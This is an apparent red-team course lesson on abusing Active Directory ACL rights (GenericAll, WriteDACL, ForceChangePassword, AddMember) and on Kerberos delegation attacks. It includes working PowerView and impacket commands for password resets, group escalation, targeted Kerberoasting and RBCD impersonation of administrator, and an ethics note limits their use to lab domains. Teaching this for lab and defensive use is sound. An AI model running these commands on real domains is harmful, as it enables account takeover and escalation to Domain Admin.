---
title: ACL Abuse and Delegation
status: draft
level: advanced
time: 90 min
created: 2026-12-20
prerequisites: [07-active-directory/02-ad-enumeration, 07-active-directory/04-credential-access-pth-ptt]
tools: [powerview, bloodhound, impacket, targetedKerberoast]
lab-safe: yes
---

# Lesson 07.05 — ACL Abuse and Delegation

> After this lesson you can abuse dangerous AD object rights (GenericAll, WriteDACL, ForceChangePassword, AddMember) and understand the delegation attacks (unconstrained / constrained / RBCD).

## 1. Concept

Every AD object has an **ACL** listing who can do what to it (**ACEs**). Misassigned rights let a low-priv user control a high-priv object. **Delegation** lets a service act "on behalf of" users; misconfigured, it lets an attacker impersonate anyone — including Domain Admins.

Analogy: ACLs are who holds keys to whose office. If the intern was accidentally given the right to reset the CEO's password, the intern owns the CEO.

New terms (→ `GLOSSARY.md`): **ACE**, **GenericAll/GenericWrite**, **WriteDACL**, **ForceChangePassword**, **unconstrained/constrained/resource-based delegation (RBCD)**.

## 2. Why it matters

- **Defender's view:** ACL sprawl and risky delegation are the hardest-to-spot, highest-impact AD misconfigs; BloodHound on your own domain surfaces them for remediation.
- **Attacker's view:** these are the "middle" of most OSCP/CRTO chains — the edges BloodHound draws between your foothold and DA.

## 3. Essential rights → actions

| Right you hold over a target | What you can do |
|---------|--------------|
| **GenericAll / GenericWrite** | Reset password, set SPN (targeted Kerberoast), set logon script |
| **ForceChangePassword** | Reset the target's password directly |
| **WriteDACL / WriteOwner** | Grant yourself GenericAll, then abuse it |
| **AddMember** (over a group) | Add yourself to that group (e.g. Domain Admins) |
| **Unconstrained delegation** (on a host you own) | Capture any user's TGT that authenticates to it |
| **Constrained / RBCD** | Impersonate any user to the configured service (S4U) |

## 4. Demonstration

**ForceChangePassword / GenericAll over a user** (from a BloodHound edge):

```powershell
# PowerView: reset svc_backup's password (you have GenericAll)
$p = ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force
Set-DomainUserPassword -Identity svc_backup -AccountPassword $p
```

Or, stealthier, **targeted Kerberoast** (set an SPN, roast, then clear it):

```bash
impacket-targetedKerberoast -d corp.local -u jdoe -p 'Spring2026!'   # auto for GenericWrite targets
```

**AddMember over a group** (add yourself to a privileged group):

```powershell
Add-DomainGroupMember -Identity 'Backup Operators' -Members jdoe
```

**WriteDACL → grant yourself GenericAll:**

```bash
impacket-dacledit -action write -rights FullControl -principal jdoe -target-dn '<targetDN>' corp.local/jdoe:'Spring2026!'
```

**Resource-based constrained delegation (RBCD)** — if you have write over a computer object:

```bash
# set a computer you control as allowed-to-delegate, then S4U-impersonate admin
impacket-rbcd -delegate-from 'ATTACK$' -delegate-to 'TARGET$' -action write corp.local/jdoe -hashes :<h>
impacket-getST -spn cifs/target.corp.local -impersonate administrator corp.local/ATTACK$ -hashes :<h>
```

What to notice: BloodHound labels the exact edge (e.g. `GenericAll`); right-click it → **Help** gives the precise abuse command. Each abuse yields a new credential/session → mark Owned → the path shortens toward DA.

## 5. Hands-on practice

Target: *your own AD lab (configure a risky ACE, e.g. GenericAll for a low user over a service account).*

1. In BloodHound, find an outbound ACL edge from an Owned node.
2. Abuse it: reset a password (ForceChangePassword/GenericAll) *or* targeted-Kerberoast via GenericWrite.
3. If a group edge exists, AddMember yourself and verify with `net group`.
4. (Advanced) Configure and exploit RBCD in the lab.
5. Re-collect BloodHound and confirm the path to DA shortened.

## 6. Verification

- [ ] I abused at least one ACL right to gain a new credential/role.
- [ ] I used BloodHound's per-edge abuse guidance.
- [ ] I can explain GenericAll vs WriteDACL.
- [ ] I understand what delegation lets an attacker impersonate.

## 7. Check yourself

1. What can you do with GenericAll over a user object?
2. How does WriteDACL become full control?
3. What is targeted Kerberoasting and when do you use it?
4. In one sentence, why is unconstrained delegation dangerous?

(Answers at the bottom.)

## 8. Ethics and safety note

Resetting passwords and altering ACLs/delegation changes the live directory and can lock out real users or break services. Lab/authorized domains only; revert changes you make. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the abused edge, the exact command, and the resulting access to `12-labs/<ad-lab>/`. Commit:

```bash
git add -A && git commit -m "redteam: add ad 07.05 (acl abuse and delegation)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Password reset denied | Right not effective | Re-check the ACE applies to *you*; WriteDACL first |
| targetedKerberoast empty | No GenericWrite targets | Use ForceChangePassword/GenericAll path instead |
| RBCD S4U fails | Missing msDS-AllowedToActOnBehalf | Confirm `rbcd -action write` succeeded; clock skew |
| Change breaks lab | Overwrote prod value | Restore original; snapshot before ACL edits |

## Further reading

- BloodHound edge help; HackTricks "ACL abuse" and "Kerberos delegation"; TheHacker Recipes delegation.

## Answers

1. Full control: reset its password, set an SPN for targeted Kerberoast, or set a logon script — effectively take the account.
2. WriteDACL lets you add an ACE granting yourself GenericAll, which you then abuse for full control.
3. Setting a temporary SPN on an account you can write to, requesting/cracking its TGS, then removing the SPN — used when you have GenericWrite but not a password reset path.
4. A host with unconstrained delegation caches the TGT of any user who authenticates to it, so coercing a DA to connect yields their TGT.
